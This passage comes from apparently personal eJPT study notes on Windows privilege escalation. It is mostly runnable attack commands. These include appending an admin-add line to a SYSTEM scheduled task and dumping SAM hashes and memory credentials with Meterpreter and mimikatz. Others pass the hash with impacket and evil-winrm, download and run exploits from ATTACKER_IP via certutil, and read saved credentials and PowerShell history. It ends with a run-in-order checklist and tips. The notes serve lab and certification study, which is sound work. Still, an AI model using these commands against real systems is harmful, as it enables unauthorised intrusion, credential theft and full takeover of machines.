# Then reuse the creds: runas, RDP, evil-winrm, or against the whole subnet.
```

### Scheduled Task Abuse

The Windows equivalent of cron abuse. A task running as SYSTEM that executes a script or binary you can modify = SYSTEM.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
schtasks /query /fo LIST /v | findstr /i "TaskName Run:As Task To Run Next Run"
# Find a task where "Run As User" = SYSTEM and "Task To Run" points to a writable file:
icacls "C:\Path\To\task_script.bat"                   # (F)/(W) for your user = writable

# Append a payload and wait for the next trigger
echo net localgroup administrators <user> /add >> "C:\Path\To\task_script.bat"
# Or replace the referenced binary entirely if you have write access to its folder.
```

> **The requirement is write access to what the task runs, plus knowing it will fire.** Note the "Next Run Time" from the query — if it's days away, this isn't a practical vector in a lab time-box.

### DLL Hijacking

If a service or SYSTEM process loads a DLL by name (not full path) from a directory you can write to, drop a malicious DLL with that name. winPEAS/PowerUp flag candidates; exploitation requires a writable directory in the DLL search order and a way to trigger the load (service restart / reboot). Higher effort than the vectors above — pursue it when the simpler ones don't apply.

### Credential Dumping (once you're Admin/SYSTEM)

```
# ── METERPRETER SESSION (SYSTEM) ─────────────────────────────
hashdump                                              # dump local SAM NTLM hashes
load kiwi                                             # mimikatz
creds_all                                             # cleartext creds + hashes from memory
lsa_dump_sam
lsa_dump_secrets
```

```powershell
# ── TARGET MACHINE (cmd as admin) — dump hives for offline extraction ──
reg save HKLM\SAM    C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
# Transfer both to attacker, then:
# ── ATTACKER MACHINE ──
# secretsdump.py -sam sam -system system LOCAL        # (impacket) → NTLM hashes
# crack with hashcat -m 1000  (see [[11-CHEATSHEETS/hashcat]]) or use them via pass-the-hash
```

### Pass the Hash

If you have NTLM hashes but can't (or don't need to) crack them, authenticate with the hash directly.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# impacket — remote command execution with just the hash
psexec.py  -hashes :NTLM_HASH Administrator@<target>
wmiexec.py -hashes :NTLM_HASH Administrator@<target>
smbexec.py -hashes :NTLM_HASH Administrator@<target>

# Evil-WinRM — remote PowerShell (WinRM, port 5985)
evil-winrm -i <target> -u Administrator -H NTLM_HASH
```

> **Pass-the-hash beats cracking** for privesc and lateral movement — if `hashdump`/`secretsdump` gives you the Administrator NTLM hash, try `psexec.py` with it before spending time on hashcat. See [[07-CREDENTIALS]].

---

## Public / Kernel Exploits

Misconfiguration-based privesc (services, `AlwaysInstallElevated`, tasks) abuses software that works as designed but was set up poorly. Public exploits are different — a **bug in Windows itself** (a driver flaw, a race condition) lets a normal user become SYSTEM. These carry MS bulletin / CVE identifiers and often have published PoCs.

### Methodology

```
1. Enumerate  → OS build, architecture, installed hotfixes
               systeminfo   (save the output)

2. Analyse    → match hotfixes against known privesc CVEs
               WES-NG (attacker, offline)  /  Watson (on target)  /  MSF suggester

3. Evaluate   → READ the exploit before running it
               Right OS build? Right architecture (x86/x64)? Will it crash the box?

4. Transfer   → move the exploit / compiled binary to the target
               certutil -urlcache -split -f http://ATTACKER_IP/exploit.exe C:\Temp\exploit.exe

5. Execute    → run it
               C:\Temp\exploit.exe

6. Verify     → confirm escalation
               whoami   →   nt authority\system
```

### Finding the Right Exploit

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# On TARGET: systeminfo > systeminfo.txt   (then transfer it back)
wes.py --update
wes.py systeminfo.txt -i "Elevation of Privilege" --exploits-only

# searchsploit for a specific KB gap or product/version
searchsploit windows kernel privilege
searchsploit windows 2016 local
```

```
# ── METERPRETER SESSION ──────────────────────────────────────
run post/multi/recon/local_exploit_suggester
```

### Common Windows Privesc Exploits Worth Knowing

|Name|Identifier|Affects|
|---|---|---|
|**MS16-032**|CVE-2016-0099|Secondary Logon handle — many unpatched Win7/8/2008/2012|
|**MS16-135**|CVE-2016-7255|Win32k — Win7–10 / Server 2008–2016|
|**MS10-015 (KiTrap0D)**|CVE-2010-0232|Older 32-bit Windows|
|**PrintNightmare**|CVE-2021-1675 / CVE-2021-34527|Print Spooler — wide range of unpatched hosts|
|**EternalBlue**|MS17-010|SMBv1 — RCE as SYSTEM (more an initial-access exploit, but lands as SYSTEM)|

### Transfer and Execute

```powershell
# ── ATTACKER MACHINE — serve the exploit ─────────────────────
python3 -m http.server 80

# ── TARGET MACHINE — download and run ────────────────────────
certutil -urlcache -split -f http://ATTACKER_IP/exploit.exe C:\Temp\exploit.exe
C:\Temp\exploit.exe
whoami                                                # nt authority\system
```

> **Evaluate before running.** Windows kernel exploits are build- and architecture-specific — the wrong one can bugcheck (BSOD) the target. Confirm the exact OS build from `systeminfo` and match it. Try misconfiguration vectors first; keep kernel exploits as a last resort.

---

## Quick Reference — Run in This Order

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

whoami /all                   # 1. Privileges? SeImpersonate = Potato → SYSTEM. In admins? Done.
cmdkey /list                  # 2. Saved credentials? → runas /savecred
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul  # 3.
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul  #    both =1?
accesschk.exe -uwcqv %USERNAME% * /accepteula  # 4. Weak/modifiable services?
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"  # 5. Unquoted paths?
schtasks /query /fo LIST /v | findstr /i "SYSTEM"  # 6. SYSTEM tasks on writable scripts?
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul  # 7. AutoLogon creds?
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul  # 8. PS history
dir C:\ /s /b 2>nul | findstr /i "unattend sysprep"  # 9. Unattended install files?
systeminfo > C:\Temp\systeminfo.txt   # 10. → feed to WES-NG for missing-patch CVEs
```

---

## eJPT Tips

- **`whoami /priv` first, always** — it's the Windows `sudo -l`. An enabled `SeImpersonatePrivilege` means PrintSpoofer or GodPotato → SYSTEM in two minutes. Service accounts (IIS/SQL) almost always have it.
- **`getsystem` in Meterpreter** — try it the instant you get a session (at the `meterpreter >` prompt, not in a `shell`). It automates named-pipe impersonation and frequently just works; afterwards every spawned shell inherits the SYSTEM token, so `whoami` = `nt authority\system` is your confirmation.
- **`cmdkey /list` is a free win** — saved credentials let you `runas /savecred` without ever knowing the password. Check it early.
- **AlwaysInstallElevated needs BOTH keys** — one key set to `1` is nothing. Verify HKCU _and_ HKLM before building the MSI.
- **Unquoted service paths are everywhere in labs** — but only exploitable if a directory earlier in the path is writable _and_ you can restart the service. Confirm both with `accesschk`/`icacls`.
- **Service payloads need `-f exe-service`** — a plain `-f exe` gets killed by the SCM (error 1053). This trips up beginners on every service vector (writable binary, weak permissions, unquoted path).
- **`sc.exe`, not `sc`, in PowerShell** — bare `sc` is an alias for `Set-Content` and won't touch services. In `cmd.exe` it's fine.
- **`whoami /priv` shows more than SeImpersonate** — `SeBackup`/`SeRestore` → dump SAM+SYSTEM → pass-the-hash; `SeTakeOwnership` → replace `utilman.exe`/`sethc.exe` with `cmd.exe` → SYSTEM from the lock screen. Priv2Admin lists what every privilege grants.
- **PowerUp both finds and exploits** — `Invoke-AllChecks` to enumerate, then `Invoke-ServiceAbuse` / `Write-ServiceBinary` to weaponise. Use compiled **SharpUp** if PowerShell is locked down.
- **Read winPEAS by colour** — red = investigate, green = it's telling you something is _secure_ (skip it). Beginners waste time on green.
- **Credential reuse wins** — a password found in unattend.xml, PowerShell history, or the registry should be tested against `runas`, RDP, WinRM, SMB, and the whole subnet before you reach for an exploit.
- **Pass-the-hash beats cracking** — dumped the Administrator NTLM hash? `psexec.py -hashes` or `evil-winrm -H` gets you in without touching hashcat.
- **`systeminfo` → WES-NG** for kernel exploits — analyse patches offline on your attacker box; nothing runs on the target, no AV risk.
- **Kernel exploits last** — they're build/architecture-specific and can BSOD the target. Exhaust Potato / services / AlwaysInstallElevated / tasks / creds first.
- **`2>nul` on every noisy command** — it's the Windows `2>/dev/null`; without it "Access is denied" errors bury the real hits.
- **`certutil` is your file-transfer swiss-army knife** — a signed Microsoft binary that downloads through most restrictions: `certutil -urlcache -split -f http://IP/file file`.